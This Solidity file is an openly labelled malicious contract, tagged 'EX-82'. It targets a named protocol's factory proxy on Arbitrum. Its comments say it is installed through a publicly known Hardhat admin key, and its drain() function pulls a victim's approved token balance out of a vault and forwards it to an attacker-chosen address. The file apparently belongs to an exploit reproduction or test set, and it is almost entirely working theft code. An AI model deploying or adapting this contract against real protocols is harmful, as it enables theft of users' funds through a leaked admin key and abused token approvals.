// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IBalanceVaultV3 {
    function transferBalanceFromVault(address _account, address _token, uint256 _amount) external;
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// @notice Malicious factory implementation for EX-82 (Diamond Protocol V2 factory proxy 0x247b33..., Arbitrum 42161).
/// @dev Deployed and installed by the publicly-known Hardhat admin key. When the TransparentUpgradeableProxy
///      delegatecalls drain(), address(this) is the factory proxy, which is a white factory for ARB and is
///      approved by the victim in BalanceVaultV3. The victim's ARB balance is pulled to the factory and
///      forwarded to `to`.
contract DiamondDrainImpl {
    function drain(address vault, address token, address victim, uint256 amount, address to) external {
        IBalanceVaultV3(vault).transferBalanceFromVault(victim, token, amount);
        uint256 bal = IERC20Like(token).balanceOf(address(this));
        require(bal > 0, "ZERO_BALANCE");
        require(IERC20Like(token).transfer(to, bal), "TRANSFER_FAILED");
    }
}
